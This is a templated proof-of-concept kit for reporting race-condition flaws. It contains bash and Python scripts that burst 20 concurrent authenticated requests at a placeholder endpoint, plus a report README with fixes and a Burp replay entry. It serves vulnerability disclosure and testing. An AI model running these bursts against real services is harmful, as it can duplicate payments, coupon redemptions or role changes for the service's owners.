---
type: race_condition
---

# Race Condition PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
#
# Burst N parallel requests against {ENDPOINT}; baseline expects 1 success,
# vulnerability shows >1 success.
set -euo pipefail

TARGET="https://{TARGET_HOST}"
TOKEN="{YOUR_USER_TOKEN}"
N=20

echo "=== Step 1: State snapshot (before) ==="
curl -sS -H "Authorization: Bearer ${TOKEN}" "${TARGET}/api/me" | tee /tmp/race_before.json | head -c 200
echo ""

echo "=== Step 2: Sequential baseline (5 calls, expect 1 success) ==="
for i in $(seq 1 5); do
  curl -sS -o /dev/null -w "seq#$i status=%{http_code}\n" \
    -X {METHOD} "${TARGET}{ENDPOINT}" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{PAYLOAD}'
done

echo "=== Step 3: Reset state (manual) — re-run the test setup ==="
echo "Press Enter when state is reset..."; read -r _

echo "=== Step 4: Parallel burst ($N requests in background) ==="
TMPDIR=$(mktemp -d)
for i in $(seq 1 $N); do
  curl -sS -o "$TMPDIR/r$i.body" -w "%{http_code}\n" \
    -X {METHOD} "${TARGET}{ENDPOINT}" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{PAYLOAD}' &
done > "$TMPDIR/codes.txt"
wait

S200=$(grep -c '^200$' "$TMPDIR/codes.txt" || true)
S409=$(grep -c '^409$' "$TMPDIR/codes.txt" || true)
S429=$(grep -c '^429$' "$TMPDIR/codes.txt" || true)
echo "200=$S200  409=$S409  429=$S429  total=$N"

echo "=== Step 5: State snapshot (after) ==="
curl -sS -H "Authorization: Bearer ${TOKEN}" "${TARGET}/api/me" | tee /tmp/race_after.json | head -c 200
echo ""
diff <(jq . /tmp/race_before.json) <(jq . /tmp/race_after.json) || true

if [[ "$S200" -gt 1 ]]; then
  echo "[VULNERABLE] $S200 of $N parallel requests succeeded (baseline allows 1)"
else
  echo "[NOT_VULNERABLE] only $S200 success; idempotency appears enforced"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

Race Condition on {ENDPOINT}.
Bursts N concurrent requests using a single HTTP/2 connection (closest
practical equivalent to Burp's single-packet attack from Python).
"""
import asyncio
import json
import sys

import httpx

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
METHOD = "{METHOD}"
TOKEN = "{YOUR_USER_TOKEN}"
N = 20
BODY = json.loads('{PAYLOAD}' or '{}')


async def burst(client: httpx.AsyncClient) -> list[int]:
    async def one():
        r = await client.request(
            METHOD, f"{TARGET}{ENDPOINT}",
            json=BODY,
            headers={"Authorization": f"Bearer {TOKEN}"},
        )
        return r.status_code
    return await asyncio.gather(*(one() for _ in range(N)))


async def state(client: httpx.AsyncClient) -> dict:
    r = await client.get(f"{TARGET}/api/me",
                         headers={"Authorization": f"Bearer {TOKEN}"})
    try:
        return r.json()
    except Exception:
        return {}


async def main() -> int:
    async with httpx.AsyncClient(http2=True, timeout=30) as client:
        before = await state(client)

        # Sequential baseline (one request at a time)
        seq_codes = []
        for _ in range(5):
            r = await client.request(
                METHOD, f"{TARGET}{ENDPOINT}", json=BODY,
                headers={"Authorization": f"Bearer {TOKEN}"},
            )
            seq_codes.append(r.status_code)
        print(f"[seq]      codes={seq_codes}  200_count={seq_codes.count(200)}")
        if seq_codes.count(200) > 1:
            print("[NOT_A_RACE] sequential calls already succeed >1; this is missing "
                  "idempotency, not a race. Document accordingly.")
            return 1

        print("\nReset target state if necessary, then press Enter...")
        try:
            input()
        except EOFError:
            pass

        codes = await burst(client)
        s200 = sum(1 for c in codes if c == 200)
        print(f"[parallel] codes={codes}")
        print(f"[parallel] 200={s200}  409={sum(1 for c in codes if c == 409)}  "
              f"429={sum(1 for c in codes if c == 429)}")

        after = await state(client)
        print(f"[state] before={json.dumps(before)[:120]}")
        print(f"[state] after ={json.dumps(after)[:120]}")

        if s200 >= 2:
            print(f"\n[VULNERABLE] race produced {s200} concurrent successes")
            return 0
        print("\n[NOT_VULNERABLE] idempotency / locking holds under burst")
        return 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
```

## README.md

```markdown
# {TITLE}

**Type**: Race Condition (TOCTOU / missing locking)
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

`{ENDPOINT}` performs a check-then-act on shared state without an atomic
guard. Sequential requests correctly enforce the constraint (only the
first succeeds); concurrent requests bypass it because the read and the
write are not in a single transaction. The PoC bursts N=20 parallel
requests over an HTTP/2 connection; ≥ 2 succeed, demonstrating duplicate
state mutation.

## Reproduction

### Prerequisites

- A test account on `{TARGET_HOST}` with a token stored in
  `{YOUR_USER_TOKEN}`.
- `python3` with `httpx[http2]` (`pip install 'httpx[http2]'`).
- Ability to reset the target state between baseline and parallel
  phases (cancel the redemption, refund, rollback transaction, etc.).

### Steps

1. Replace `{YOUR_USER_TOKEN}` and `{PAYLOAD}` in `poc.py`.
2. Run `python3 poc.py`.
3. Sequential phase: 1 success, 4 failures (proves idempotency works
   under non-concurrent conditions).
4. Reset state when prompted.
5. Parallel phase: ≥ 2 successes; the `/api/me` snapshot diff
   (`before` vs `after`) shows state mutated more than once.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Direct economic loss** when the endpoint applies discounts,
  redeems coupons, or transfers funds.
- **Privilege escalation** when the race targets role assignment,
  invitation acceptance, or 2FA enrollment.
- **Inventory / quota bypass** when limits are check-then-act.
- Combined with single-packet HTTP/2 attacks, the success ratio scales
  with concurrency.

## Suggested Fix

1. Wrap the check-then-act in a **database transaction with row-level
   locking** (`SELECT ... FOR UPDATE`, `WITH ... SET ... WHERE
   condition`).
2. Or use a **unique index / `ON CONFLICT`** on the natural key
   (`(user_id, coupon_code)`).
3. **Idempotency keys** for state-changing endpoints — reject duplicate
   requests with the same key.
4. For non-DB resources, use a distributed lock (Redis SETNX, etcd
   leases) or a single-writer queue.
5. Keep rate limiting (HTTP 429) as defense-in-depth, but never as the
   primary control — it does not stop a single burst window.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Authorization: Bearer {YOUR_USER_TOKEN}
Content-Type: application/json

{PAYLOAD}
]]></request>
    <comment>Race condition — replay 20× via Turbo Intruder single-packet attack</comment>
  </item>
</items>
```
